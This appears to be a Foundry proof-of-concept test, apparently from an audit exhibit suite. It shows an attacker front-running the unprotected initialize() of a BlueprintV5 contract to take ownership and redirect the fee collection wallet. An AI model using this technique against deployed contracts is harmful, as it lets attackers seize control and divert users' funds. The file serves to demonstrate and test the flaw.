// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {BlueprintV5} from "../../src/BlueprintV5.sol";

contract Exploit_230_L07b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA77AC);

        // Fresh deployment: initialize() is publicly callable before the legitimate initializer.
        BlueprintV5 fresh = new BlueprintV5();
        vm.prank(attacker);
        fresh.initialize();
        assertEq(fresh.owner(), attacker, "attacker not owner");

        // Attacker as owner can invoke onlyOwner setters.
        vm.prank(attacker);
        fresh.setFeeCollectionWalletAddress(address(0xBEEF));
        assertEq(fresh.feeCollectionWalletAddress(), address(0xBEEF), "onlyOwner setter failed");

        // Legitimate deployer's initialize now fails (already initialized).
        vm.expectRevert();
        fresh.initialize();
    }
}
